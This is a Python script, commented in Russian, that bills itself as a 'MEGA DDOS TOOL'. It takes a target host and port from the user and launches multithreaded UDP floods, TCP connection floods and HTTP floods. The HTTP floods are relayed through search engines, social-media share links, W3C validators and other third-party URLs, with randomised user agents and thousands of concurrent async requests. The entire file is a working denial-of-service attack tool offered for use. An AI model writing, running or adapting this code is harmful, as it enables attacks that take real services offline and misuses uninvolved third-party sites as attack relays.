#!/usr/bin/python3
# -*- coding: utf-8 -*-

from time import sleep
from colorama import Fore, Style
from user_agent import generate_user_agent
import time, sys, os, socket, threading, random, requests, ssl, urllib3
import asyncio
import aiohttp
from fake_useragent import UserAgent

# DISABLE SSL WARNINGS
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# GLOBAL VARS
bytes = random._urandom(65500)  # УВЕЛИЧИЛ ПАКЕТЫ ДО МАКСИМУМА
n = 0
success_attacks = 0
failed_attacks = 0

# СОЗДАЕМ МЕГА-СПИСКИ ДЛЯ АТАКИ
def create_mega_bots():
    bots = []
    
    # ПОИСКОВИКИ
    search_engines = [
        'https://www.google.com/search?q=',
        'https://www.bing.com/search?q=', 
        'https://search.yahoo.com/search?p=',
        'https://duckduckgo.com/?q=',
        'https://yandex.com/search/?text=',
        'https://www.baidu.com/s?wd='
    ]
    
    # СОЦСЕТИ
    social_media = [
        'https://www.facebook.com/sharer/sharer.php?u=',
        'https://twitter.com/intent/tweet?url=',
        'https://www.linkedin.com/sharing/share-offsite/?url=',
        'https://pinterest.com/pin/create/button/?url=',
        'https://reddit.com/submit?url=',
        'https://tumblr.com/widgets/share/tool?canonicalUrl='
    ]
    
    # CDN И СЕРВИСЫ
    cdn_services = [
        'https://drive.google.com/viewerng/viewer?url=',
        'https://validator.w3.org/check?uri=',
        'https://jigsaw.w3.org/css-validator/validator?uri=',
        'https://www.online-translator.com/url/translation.aspx?direction=er&sourceURL=',
        'https://add.my.yahoo.com/rss?url=',
        'https://r.jina.ai/'
    ]
    
    bots.extend(search_engines)
    bots.extend(social_media) 
    bots.extend(cdn_services)
    
    # ДУБЛИРУЕМ ДЛЯ МОЩНОСТИ
    bots = bots * 5
    return bots

mega_bots = create_mega_bots()

# МЕГА-ХЕДЕРС
def create_mega_headers():
    ua = UserAgent()
    return {
        'User-Agent': ua.random,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
        'Accept-Encoding': 'gzip, deflate, br',
        'Cache-Control': 'no-cache',
        'Connection': 'keep-alive',
        'Upgrade-Insecure-Requests': '1',
        'DNT': '1'
    }

# АСИНХРОННАЯ МЕГА-АТАКА
async def async_mega_attack(session, url, proxy=None):
    global n, success_attacks, failed_attacks
    try:
        async with session.get(url, headers=create_mega_headers(), proxy=proxy, 
                             ssl=False, timeout=aiohttp.ClientTimeout(total=10)) as response:
            n += 1
            success_attacks += 1
            print(Fore.GREEN + f'[🔥 {n}] MEGA PACKET SENT! Status: {response.status}' + Style.RESET_ALL)
    except Exception as e:
        failed_attacks += 1
        print(Fore.RED + f'[💀 {n}] Failed: {str(e)[:50]}' + Style.RESET_ALL)

# UDP FLOOD - УСИЛЕННЫЙ
def udp_flood():
    global n, hostIP
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    while True:
        try:
            s.sendto(bytes, (hostIP, Port))
            n += 1
            print(Fore.YELLOW + f'[💥 {n}] UDP FLOOD PACKET SENT! <{hostIP}:{Port}>' + Style.RESET_ALL)
        except:
            print(Fore.RED + f'[!] UDP Flood Error' + Style.RESET_ALL)

# TCP SYN FLOOD
def syn_flood():
    global n, hostIP
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((hostIP, Port))
            s.send(b'GET / HTTP/1.1\r\nHost: ' + hostIP.encode() + b'\r\n\r\n')
            s.close()
            n += 1
            print(Fore.CYAN + f'[⚡ {n}] TCP SYN FLOOD PACKET!' + Style.RESET_ALL)
        except:
            pass

# HTTP FLOOD - МЕГА МОЩНЫЙ
def http_flood():
    global n
    session = requests.Session()
    session.verify = False
    
    while True:
        try:
            url = random.choice(mega_bots) + f"http://{hostname}"
            response = session.get(url, headers=create_mega_headers(), timeout=5)
            n += 1
            print(Fore.MAGENTA + f'[🌐 {n}] HTTP FLOOD! Status: {response.status_code}' + Style.RESET_ALL)
        except:
            print(Fore.RED + '[!] HTTP Flood Error' + Style.RESET_ALL)

# ЗАПУСК ВСЕХ АТАК ОДНОВРЕМЕННО
def start_all_attacks():
    threads = []
    
    # UDP FLOOD
    for _ in range(Thre):
        t = threading.Thread(target=udp_flood)
        t.daemon = True
        threads.append(t)
        t.start()
    
    # TCP SYN FLOOD  
    for _ in range(Thre):
        t = threading.Thread(target=syn_flood)
        t.daemon = True
        threads.append(t)
        t.start()
    
    # HTTP FLOOD
    for _ in range(Thre):
        t = threading.Thread(target=http_flood)
        t.daemon = True
        threads.append(t)
        t.start()
    
    # АСИНХРОННАЯ АТАКА
    async def run_async_attack():
        connector = aiohttp.TCPConnector(limit=1000, verify_ssl=False)
        timeout = aiohttp.ClientTimeout(total=30)
        
        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
            tasks = []
            for _ in range(1000):  # 1000 ОДНОВРЕМЕННЫХ ЗАПРОСОВ
                url = random.choice(mega_bots) + f"http://{hostname}"
                task = async_mega_attack(session, url)
                tasks.append(task)
            
            await asyncio.gather(*tasks, return_exceptions=True)
    
    # ЗАПУСКАЕМ АСИНХРОННУЮ АТАКУ В ОТДЕЛЬНОМ ПОТОКЕ
    def run_async():
        asyncio.run(run_async_attack())
    
    for _ in range(5):  # 5 АСИНХРОННЫХ ПУЛОВ
        t = threading.Thread(target=run_async)
        t.daemon = True
        threads.append(t)
        t.start()

# ОСНОВНОЙ КОД
os.system('cls' if os.name == 'nt' else 'clear')

banner = (Fore.RED + """
╔═══╗╔═══╗╔═══╗╔══╗╔═══╗╔═══╗╔═══╗
║╔═╗║║╔══╝║╔═╗║║╔╗║║╔══╝║╔═╗║║╔═╗║
║╚═╝║║╚══╗║╚═╝║║╚╝║║╚══╗║╚═╝║║╚═╝║
║╔╗╔╝║╔══╝║╔╗╔╝║╔╗║║╔══╝║╔╗╔╝║╔╗╔╝
║║║╚╗║╚══╗║║║╚╗║║║║║╚══╗║║║╚╗║║║╚╗
╚╝╚═╝╚═══╝╚╝╚═╝╚╝╚╝╚═══╝╚╝╚═╝╚╝╚═╝
""" + Style.RESET_ALL)

print(banner)
print(Fore.YELLOW + '🔥 MEGA DDOS TOOL - ULTIMATE POWER 🔥' + Style.RESET_ALL)
print('====================================')

hostname = input(Fore.CYAN + '[+] Enter Target URL (example.com) >> ' + Style.RESET_ALL)
if not hostname:
    print('[!] No URL provided')
    sys.exit()

try:
    hostIP = socket.gethostbyname(hostname)
except socket.gaierror:
    print('[!] Invalid URL')
    sys.exit()

Port = input(Fore.CYAN + '[+] Port (Default: 80) >> ' + Style.RESET_ALL) or 80
Port = int(Port)

Thre = input(Fore.CYAN + '[+] Threads (Default: 500) >> ' + Style.RESET_ALL) or 500  
Thre = int(Thre)

print(Fore.RED + f'\n[!] STARTING MEGA DDOS ATTACK ON {hostIP}:{Port}' + Style.RESET_ALL)
print(Fore.RED + '[!] PRESS CTRL+C TO STOP' + Style.RESET_ALL)

try:
    start_all_attacks()
    
    # СТАТИСТИКА
    while True:
        time.sleep(5)
        print(Fore.GREEN + f'\n[STATS] Success: {success_attacks} | Failed: {failed_attacks} | Total: {n}' + Style.RESET_ALL)
        
except KeyboardInterrupt:
    print(Fore.RED + '\n[!] ATTACK STOPPED' + Style.RESET_ALL)
    print(Fore.GREEN + f'[FINAL STATS] Total Packets Sent: {n}' + Style.RESET_ALL)
